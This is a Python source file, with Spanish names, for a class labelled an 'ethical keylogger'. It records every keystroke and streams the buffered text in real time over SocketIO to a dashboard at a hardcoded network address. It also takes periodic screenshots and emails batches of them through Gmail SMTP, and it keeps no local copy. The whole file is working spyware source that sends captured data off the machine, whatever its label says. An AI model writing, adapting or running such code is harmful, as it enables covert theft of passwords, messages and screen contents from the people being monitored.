from pynput import keyboard
import datetime
import threading
import time
import socketio
from capturador import CapturadorPantalla
import sys

class KeyloggerEtico:
    def __init__(self):
        self.ejecutando = True
        self.listener = None
        self.buffer_teclas = []
        self.ultimo_envio_teclas = time.time()
        
        # ===== CONFIGURACIÓN FIJA =====
        self.dashboard_url = 'http://192.168.0.106:5000'
        self.intervalo_capturas = 60  # 1 minuto para dashboard
        
        # Email: 5 capturas cada 3 minutos
        self.email_config = {
            "remitente": "",
            "password": "",
            "destinatario": "",
            "servidor": "smtp.gmail.com",
            "puerto": 587,
            "intervalo_minutos": 3,
            "capturas_por_envio": 5
        }
        # ==============================
        
        print(f"📸 Inicializando capturador de pantalla...")
        print(f"🌐 Dashboard: {self.dashboard_url}")
        print(f"📧 Email: {self.email_config['capturas_por_envio']} capturas cada {self.email_config['intervalo_minutos']} minutos")
        
        # Inicializar capturador de pantalla (sin ruta base)
        self.capturador = CapturadorPantalla(
            dashboard_url=self.dashboard_url,
            email_config=self.email_config
        )
        
        # Configurar SocketIO
        self.sio_teclas = socketio.Client()
        self.conectado_teclas = False
        
        # Hilo para capturas periódicas
        self.capturas_activas = False
    
    def conectar_socket_teclas(self):
        """Conecta al dashboard para envío de teclas"""
        def conectar():
            intentos = 0
            max_intentos = 5
            while intentos < max_intentos and self.ejecutando:
                try:
                    print(f"Intentando conectar al dashboard ({intentos+1}/{max_intentos})...")
                    self.sio_teclas.connect(self.dashboard_url, wait_timeout=5)
                    self.conectado_teclas = True
                    print("✅ Conectado al dashboard (envío de teclas)")
                    break
                except Exception as e:
                    intentos += 1
                    print(f"⚠️ Intento {intentos}/{max_intentos} falló: {e}")
                    if intentos < max_intentos:
                        time.sleep(5)
            
            if not self.conectado_teclas:
                print("⚠️ No se pudo conectar al dashboard")
        
        hilo = threading.Thread(target=conectar, daemon=True)
        hilo.start()
    
    def enviar_buffer_teclas(self):
        """Envía el buffer acumulado de teclas al dashboard"""
        if self.buffer_teclas and self.conectado_teclas:
            try:
                texto_completo = ''.join(self.buffer_teclas)
                timestamp = datetime.datetime.now().isoformat()
                
                self.sio_teclas.emit('nuevas_teclas', {
                    'texto': texto_completo,
                    'timestamp': timestamp,
                    'cantidad': len(self.buffer_teclas)
                })
                
                print(f"📤 Enviadas {len(self.buffer_teclas)} teclas al dashboard")
                self.buffer_teclas = []
                self.ultimo_envio_teclas = time.time()
                
            except Exception as e:
                print(f"⚠️ Error enviando teclas: {e}")
    
    def on_press(self, key):
        """Maneja el evento de presión de tecla"""
        if not self.ejecutando:
            return False
        
        tecla_str = ""
        try:
            if key.char is not None:
                tecla_str = key.char
            else:
                tecla_str = ""
        except AttributeError:
            special_keys = {
                keyboard.Key.space: "[SPACE]",
                keyboard.Key.enter: "\n",
                keyboard.Key.tab: "[TAB]",
                keyboard.Key.backspace: "[BACKSPACE]",
                keyboard.Key.delete: "[DELETE]",
                keyboard.Key.shift: "[SHIFT]",
                keyboard.Key.ctrl: "[CTRL]",
                keyboard.Key.alt: "[ALT]",
                keyboard.Key.esc: "[ESC]",
                keyboard.Key.up: "[UP]",
                keyboard.Key.down: "[DOWN]",
                keyboard.Key.left: "[LEFT]",
                keyboard.Key.right: "[RIGHT]"
            }
            if key in special_keys:
                tecla_str = special_keys[key]
            else:
                tecla_str = f"[{key.name.upper()}]"
        
        if tecla_str:
            self.buffer_teclas.append(tecla_str)
            
            tiempo_actual = time.time()
            if tecla_str == "\n" or (tiempo_actual - self.ultimo_envio_teclas) > 0.5:
                self.enviar_buffer_teclas()
    
    def on_release(self, key):
        """Maneja el evento de liberación de tecla"""
        pass
    
    def iniciar_capturas_periodicas(self):
        """Inicia capturas de pantalla periódicas"""
        self.capturas_activas = True
        
        def capturar_periodicamente():
            print(f"📸 Capturas periódicas cada {self.intervalo_capturas} segundos")
            contador = 0
            while self.capturas_activas and self.ejecutando:
                try:
                    self.capturador.capturar_pantalla()
                    
                    if self.buffer_teclas:
                        self.enviar_buffer_teclas()
                        
                except Exception as e:
                    print(f"⚠️ Error en captura: {e}")
                
                for _ in range(self.intervalo_capturas):
                    if not self.capturas_activas or not self.ejecutando:
                        break
                    time.sleep(1)
        
        hilo_capturas = threading.Thread(target=capturar_periodicamente, daemon=True)
        hilo_capturas.start()
    
    def detener_capturas(self):
        """Detiene las capturas periódicas"""
        self.capturas_activas = False
        if self.buffer_teclas:
            self.enviar_buffer_teclas()
        print("📸 Capturas periódicas detenidas")
    
    def start(self):
        """Inicia el keylogger"""
        print("\n" + "="*50)
        print("🔐 KEYLOGGER ÉTICO INICIADO")
        print("="*50)
        print(f"📤 Enviando teclas al dashboard en tiempo real")
        print(f"📸 Capturas a dashboard: cada {self.intervalo_capturas} segundos")
        print(f"📧 Email: {self.email_config['capturas_por_envio']} capturas cada {self.email_config['intervalo_minutos']} minutos")
        print(f"🌐 Dashboard: {self.dashboard_url}")
        print("💾 Sin almacenamiento local")
        print("="*50 + "\n")
        
        self.conectar_socket_teclas()
        self.iniciar_capturas_periodicas()
        
        try:
            with keyboard.Listener(on_press=self.on_press, on_release=self.on_release) as self.listener:
                self.listener.join()
        except Exception as e:
            print(f"⚠️ Error en listener: {e}")
        
        self.detener_capturas()
        if self.conectado_teclas:
            self.sio_teclas.disconnect()
        print("\n✅ Keylogger detenido correctamente")
    
    def stop(self):
        """Detiene el keylogger"""
        self.ejecutando = False
        if self.listener:
            self.listener.stop()